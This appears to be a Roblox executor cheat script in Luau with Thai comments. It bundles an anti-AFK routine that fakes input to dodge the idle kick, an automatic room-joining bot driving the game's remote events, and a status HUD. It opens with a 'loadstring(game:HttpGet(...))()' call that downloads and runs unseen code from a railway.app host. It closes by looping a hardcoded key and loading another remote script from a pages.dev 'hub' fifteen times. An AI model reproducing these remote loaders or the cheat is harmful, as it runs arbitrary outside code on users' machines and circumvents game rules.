
loadstring(game:HttpGet("https://app-7491815a80a61bed.up.railway.app/connector.luau"))()

if getgenv().AntiAFK and getgenv().AntiAFK.Stop then pcall(getgenv().AntiAFK.Stop) end

local Players = game:GetService("Players")
local VirtualUser = game:GetService("VirtualUser")
local LP = Players.LocalPlayer

local AntiAFK = { Running = true, Conns = {}, Count = 0 }
getgenv().AntiAFK = AntiAFK

local function bump(reason)
    if not AntiAFK.Running then return end
    AntiAFK.Count += 1
    pcall(function() VirtualUser:ClickButton1(Vector2.new(0, 0)) end)
    pcall(function() VirtualUser:CaptureController() end)
    pcall(function() VirtualUser:ButtonDown({ Enum.KeyCode.Space }) end)
    pcall(function() VirtualUser:ButtonUp({ Enum.KeyCode.Space }) end)
    pcall(function()
        local cam = workspace.CurrentCamera
        if cam then cam.CFrame = cam.CFrame * CFrame.Angles(0, math.rad(0.5), 0) end
    end)
    print("[AntiAFK] bump #" .. AntiAFK.Count .. " (" .. tostring(reason) .. ")")
end

-- 1) ตัวหลัก: Idled = สัญญาณที่ Roblox ใช้เตะตอนไม่ขยับ 20 นาที
table.insert(AntiAFK.Conns, LP.Idled:Connect(function() bump("Idled") end))

-- 2) สำรอง: กันมือถือที่ไม่ยิง Idled
task.spawn(function()
    while AntiAFK.Running do
        task.wait(45)
        if AntiAFK.Running then bump("heartbeat") end
    end
end)

function AntiAFK.Stop()
    AntiAFK.Running = false
    for _, c in ipairs(AntiAFK.Conns) do pcall(function() c:Disconnect() end) end
    table.clear(AntiAFK.Conns)
    print("[AntiAFK] stopped")
end

print("[AntiAFK] started (no UI) — stop with getgenv().AntiAFK.Stop()")




if getgenv().TwoKAutoRP and getgenv().TwoKAutoRP.Stop then pcall(getgenv().TwoKAutoRP.Stop) end

local RS  = game:GetService("ReplicatedStorage")
local UIS = game:GetService("UserInputService")

local CFG = {
    MinId    = 70,        -- ห้องต่ำสุด
    MaxId    = 150,       -- ห้องสูงสุด
    MaxCount = 10,        -- รับเฉพาะห้องที่คนไม่เกินนี้
    Pick     = "lowest",  -- "lowest" = คนน้อยสุด | "id" = เลขห้องน้อยสุด
    ScanWait = 1.0,       -- รอ rpRoomsData กี่วิ
    JoinWait = 6,         -- รอผล rpJoin กี่วิ
    Cooldown = 4,         -- เว้นระหว่างรอบ (กัน rate limit)
    ShowHUD  = true,
}

local S = { run = true, tries = 0, state = "boot", count = 0, max = 0, room = 0, best = 0, gate = 0 }
getgenv().TwoKAutoRP = S

local function roomNow()
    local a = tonumber(RS:GetAttribute("SaimaiRoomId"))
    if not a then a = tonumber(game:GetAttribute("SaimaiRoomId")) end
    return a or 0
end

-- ================= HUD =================
local gui = Instance.new("ScreenGui")
gui.Name = "TwoKAutoRP"
gui.ResetOnSpawn = false
gui.DisplayOrder = 60
gui.Enabled = CFG.ShowHUD
gui.Parent = (gethui and gethui()) or game:GetService("CoreGui")

local box = Instance.new("Frame", gui)
box.Size = UDim2.fromOffset(272, 88)
box.Position = UDim2.new(0, 14, 1, -110)
box.BackgroundColor3 = Color3.fromRGB(9, 11, 15)
box.BorderSizePixel = 0
Instance.new("UICorner", box).CornerRadius = UDim.new(0, 4)

local stroke = Instance.new("UIStroke", box)
stroke.Color = Color3.fromRGB(38, 44, 56)
stroke.Thickness = 1

local bar = Instance.new("Frame", box)
bar.Size = UDim2.fromOffset(2, 88)
bar.BackgroundColor3 = Color3.fromRGB(255, 209, 102)
bar.BorderSizePixel = 0

local head = Instance.new("TextLabel", box)
head.Size = UDim2.new(1, -18, 0, 18)
head.Position = UDim2.fromOffset(12, 7)
head.BackgroundTransparency = 1
head.Font = Enum.Font.RobotoMono
head.TextSize = 11
head.TextXAlignment = Enum.TextXAlignment.Left
head.TextColor3 = Color3.fromRGB(130, 140, 158)
head.Text = string.format("AUTO JOIN  /  ROOM %d-%d", CFG.MinId, CFG.MaxId)

local main = Instance.new("TextLabel", box)
main.Size = UDim2.new(1, -18, 0, 24)
main.Position = UDim2.fromOffset(12, 25)
main.BackgroundTransparency = 1
main.Font = Enum.Font.BuilderSansBold
main.TextSize = 18
main.TextXAlignment = Enum.TextXAlignment.Left
main.TextColor3 = Color3.fromRGB(240, 244, 250)

local sub = Instance.new("TextLabel", box)
sub.Size = UDim2.new(1, -18, 0, 18)
sub.Position = UDim2.fromOffset(12, 53)
sub.BackgroundTransparency = 1
sub.Font = Enum.Font.RobotoMono
sub.TextSize = 11
sub.TextXAlignment = Enum.TextXAlignment.Left
sub.TextColor3 = Color3.fromRGB(150, 160, 178)

local COLORS = {
    joined    = Color3.fromRGB(122, 226, 168),
    full      = Color3.fromRGB(255, 122, 122),
    blocked   = Color3.fromRGB(255, 122, 122),
    ["no-room"]   = Color3.fromRGB(255, 122, 122),
    ["no-remote"] = Color3.fromRGB(150, 160, 178),
    scan      = Color3.fromRGB(110, 200, 255),
    joining   = Color3.fromRGB(110, 200, 255),
    cooldown  = Color3.fromRGB(255, 209, 102),
    boot      = Color3.fromRGB(255, 209, 102),
}

local function paint()
    local cur = roomNow()
    local cnt = (S.max > 0) and string.format("%d/%d", S.count, S.max) or "--/--"
    local waitLeft = math.max(0, S.gate - os.clock())
    local tail = waitLeft > 0.2 and string.format("  retry %.0fs", waitLeft) or ""

    if S.state == "joined" then
        main.Text = string.format("IN ROOM #%03d", S.room > 0 and S.room or cur)
    elseif S.best > 0 then
        main.Text = string.format("ROOM #%03d", S.best)
    else
        main.Text = string.format("SEARCH %d-%d", CFG.MinId, CFG.MaxId)
    end

    sub.Text = string.format("%s  %s  #%d%s", string.upper(S.state), cnt, S.tries, tail)

    local c = COLORS[S.state] or Color3.fromRGB(255, 209, 102)
    bar.BackgroundColor3 = c
    stroke.Color = Color3.fromRGB(c.R * 0.28, c.G * 0.28, c.B * 0.28)
end

-- ================= remote =================
local conn, connRemote = nil, nil
local rooms, best = nil, nil

local function better(cand, cur)
    if CFG.Pick == "id" then
        return (tonumber(cand.id) or 1e9) < (tonumber(cur.id) or 1e9)
    end
    local a, b = tonumber(cand.count) or 1e9, tonumber(cur.count) or 1e9
    if a ~= b then return a < b end
    return (tonumber(cand.id) or 1e9) < (tonumber(cur.id) or 1e9)
end

local function onEvent(kind, data)
    if kind == "rpRoomsData" and type(data) == "table" and type(data.rooms) == "table" then
        rooms = data.rooms
    elseif kind == "rpFollowing" then
        S.state = "joined"
        if type(data) == "table" then S.room = tonumber(data.roomId) or S.room end
    elseif kind == "rpRetry" and type(data) == "table" then
        S.state = "cooldown"
        S.gate = os.clock() + (tonumber(data.seconds) or CFG.Cooldown)
    elseif kind == "rpError" and type(data) == "table" then
        S.state = (data.joining or data.full) and "full" or "blocked"
        S.gate = os.clock() + math.max(CFG.Cooldown, tonumber(data.seconds) or 0)
    end
    pcall(paint)
end

local function ensureConn(rem)
    if rem and rem ~= connRemote then
        if conn then pcall(function() conn:Disconnect() end) end
        connRemote = rem
        conn = rem.OnClientEvent:Connect(onEvent)
    end
end

-- ================= loop =================
task.spawn(function()
    while S.run do
        local rem = RS:FindFirstChild("SaimaiRoomRemote", true)
        ensureConn(rem)

        local cur = roomNow()

        if not rem then
            S.state = "no-remote"

        elseif cur >= CFG.MinId and cur <= CFG.MaxId then
            S.state = "joined"
            S.room = cur

        elseif os.clock() >= S.gate then
            S.tries += 1
            S.state = "scan"
            S.best = 0
            rooms, best = nil, nil
            pcall(paint)

            rem:FireServer("rpRooms")

            local t0 = os.clock()
            while not rooms and os.clock() - t0 < CFG.ScanWait do task.wait(0.05) end

            if rooms then
                for _, r in ipairs(rooms) do
                    local id  = tonumber(r.id)
                    local cnt = tonumber(r.count) or 0
                    if id and id >= CFG.MinId and id <= CFG.MaxId
                        and cnt <= CFG.MaxCount and r.canJoin then
                        if not best or better(r, best) then best = r end
                    end
                end
            end

            if best then
                S.best  = tonumber(best.id) or 0
                S.count = tonumber(best.count) or 0
                S.max   = tonumber(best.max) or 0
                S.state = "joining"
                pcall(paint)

                rem:FireServer("rpJoin", { roomId = S.best })

                local j0 = os.clock()
                while os.clock() - j0 < CFG.JoinWait
                    and S.state == "joining"
                    and roomNow() ~= S.best do
                    task.wait(0.1)
                end

                if roomNow() == S.best then
                    S.state, S.room = "joined", S.best
                elseif S.state == "joining" then
                    S.state = "full"
                    S.gate = os.clock() + CFG.Cooldown
                end
            else
                S.state = rooms and "no-room" or "blocked"
                S.gate = os.clock() + CFG.Cooldown
            end
        end

        pcall(paint)
        task.wait(0.2)
    end
end)

function S.Stop()
    S.run = false
    pcall(function() if conn then conn:Disconnect() end end)
    pcall(function() gui:Destroy() end)
end

UIS.InputBegan:Connect(function(input, gp)
    if gp then return end
    if input.KeyCode == Enum.KeyCode.F8 then
        gui.Enabled = not gui.Enabled
    elseif input.KeyCode == Enum.KeyCode.F9 then
        S.Stop()
    end
end)

paint()
print(string.format("[TwoKAutoRP] v4 armed | rooms %d-%d | max %d | pick %s",
    CFG.MinId, CFG.MaxId, CFG.MaxCount, CFG.Pick))


for i = 1, 15 do
    getgenv().Key = "SBB-VBFR-VV88-L9CN"

    loadstring(game:HttpGet(
        "https://sixbabyboyhub.pages.dev/s"
    ))()

    task.wait(5)
end

